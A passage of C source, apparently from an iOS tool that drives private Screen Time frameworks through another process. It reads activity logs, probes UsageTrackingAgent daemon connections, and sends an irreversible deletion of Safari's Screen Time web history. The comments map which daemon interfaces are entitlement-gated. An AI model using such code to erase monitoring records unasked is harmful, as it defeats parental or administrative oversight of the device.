        }
        uint64_t count = sbis_count_of(bundles, "count");
        if (r_is_objc_ptr(bundles) || r_is_objc_ptr(weekly)) {
            answered++;
            char sum[384] = {0};
            if (r_is_objc_ptr(weekly))
                st_describe_usage(weekly, sum, sizeof(sum));
            snprintf(routeC, sizeof(routeC),
                     "C screentime-core: locallyUsedBundles=%llu weekly=%s%s%s",
                     (unsigned long long)count,
                     sum[0] ? sum : "(nil)",
                     err[0] ? " error=" : "", err);
        } else {
            snprintf(routeC, sizeof(routeC),
                     "C screentime-core: no answer (%s)",
                     err[0] ? err : "nil result");
        }
        printf("[STACTIVITY] diag: routeC %s\n", routeC);
    }
    // Route D: direct daemon connection probe (2026-12-30 user
    // question: can the daemon be called?). The 24A446
    // UsageTrackingAgent listener (USXPCListenerDelegate IMP
    // 0x10001f904) accepts the plain service with no entitlement
    // check but only exports the monitoring interface; .private
    // requires connectionHasPrivateEntitlement:
    // (com.apple.private.usage-tracking only, no alternative) and
    // .data-access requires the family-controls app-and-website-usage
    // entitlement. resetDeviceActivityDataWithReplyHandler: itself
    // re-checks the private entitlement and otherwise replies
    // RequiresPrivateUsageTrackingAgentEntitlement, so even a
    // constructed reply block or a synchronous proxy cannot reach
    // the delete. This probe only opens each stock connection class,
    // resumes it and reads processIdentifier (transport evidence,
    // not a method call), then invalidates.
    char routeD[384] = {0};
    {
        const char *classes[3] = {
            "USTrackingAgentConnection",
            "USTrackingAgentPrivateConnection",
            "USTrackingAgentDataAccessConnection",
        };
        const char *labels[3] = {"plain", "private", "data-access"};
        char parts[3][96] = {{0}, {0}, {0}};
        for (int i = 0; i < 3; i++) {
            uint64_t cls = r_class(classes[i]);
            uint64_t conn = (r_is_objc_ptr(cls) &&
                             r_responds(cls, "newConnection"))
                ? r_msg2_main(cls, "newConnection", 0, 0, 0, 0) : 0;
            long pid = -1;
            if (r_is_objc_ptr(conn)) {
                if (r_responds(conn, "resume"))
                    r_msg2_main(conn, "resume", 0, 0, 0, 0);
                usleep(300000);
                if (r_responds(conn, "processIdentifier"))
                    pid = (long)(int64_t)r_msg2_main(
                        conn, "processIdentifier", 0, 0, 0, 0);
                if (r_responds(conn, "invalidate"))
                    r_msg2_main(conn, "invalidate", 0, 0, 0, 0);
            }
            snprintf(parts[i], sizeof(parts[i]), "%s pid=%ld",
                     labels[i], pid);
            printf("[STACTIVITY] diag: daemon probe %s\n", parts[i]);
        }
        snprintf(routeD, sizeof(routeD),
                 "D daemon-probe: %s, %s, %s (pid>0 is transport only; "
                 "private/data-access method calls are entitlement-"
                 "gated in the daemon, see audit)",
                 parts[0], parts[1], parts[2]);
    }

    snprintf(resultOut, resultOutLen,
             "Activity log, last 24 hours (routes answered %d/3). "
             "%s | %s | %s | %s",
             answered, routeA, routeB, routeC, routeD);
    printf("[STACTIVITY] verdict: read answered=%d/3\n", answered);
    log_user("[STACTIVITY] Activity log read (last 24h): routes "
             "answered %d/3. Details in the Screen Time section and "
             "the backup file.\n", answered);
    return answered > 0;
}

bool sb_screentime_activity_delete_web_history_in_session(
    char *resultOut, size_t resultOutLen)
{
    if (!resultOut || !resultOutLen) return false;
    resultOut[0] = '\0';
    st_dlopen_core();
    uint64_t client = st_new_client("STPrivateServiceClient");
    const char *sel = "deleteAllWebHistoryForApplication:completionHandler:";
    if (!client || !r_responds(client, sel)) {
        snprintf(resultOut, resultOutLen,
                 "Web history deletion unavailable: %s missing in "
                 "ScreenTimeCore. Nothing was sent.", sel);
        printf("[STACTIVITY] verdict: delete-web unavailable\n");
        return false;
    }
    uint64_t app = r_nsstr_retained("com.apple.mobilesafari");
    // Nil handler is safe here: the client's wrapper block nil-checks
    // the captured handler before calling it (24A446 disassembly).
    // The daemon reply therefore lands in framework code, and success
    // is judged by the read-back the caller performs next, not assumed.
    r_msg2_main(client, sel, app, 0, 0, 0);
    bool completed = r_last_main_ok();
    if (r_is_objc_ptr(app)) r_msg2(app, "release", 0, 0, 0, 0);
    printf("[STACTIVITY] diag: deleteAllWebHistory sent completed=%d\n",
           completed);
    if (!completed) {
        snprintf(resultOut, resultOutLen,
                 "Web history deletion dispatch did not complete; "
                 "outcome unknown. Read the activity log again to judge.");
        printf("[STACTIVITY] verdict: delete-web unknown\n");
        return false;
    }
    snprintf(resultOut, resultOutLen,
             "Web/media history deletion for com.apple.mobilesafari "
             "sent to ScreenTimeAgent. App-usage history is not "
             "affected. This cannot be undone; the backup file is a "
             "record only. Read the activity log again to verify.");
    printf("[STACTIVITY] verdict: delete-web sent (verify by read)\n");
    log_user("[STACTIVITY] Web/media history deletion sent for "
             "com.apple.mobilesafari (explicit user action). "
             "App-usage history untouched; deletion is irreversible.\n");
    return true;
}
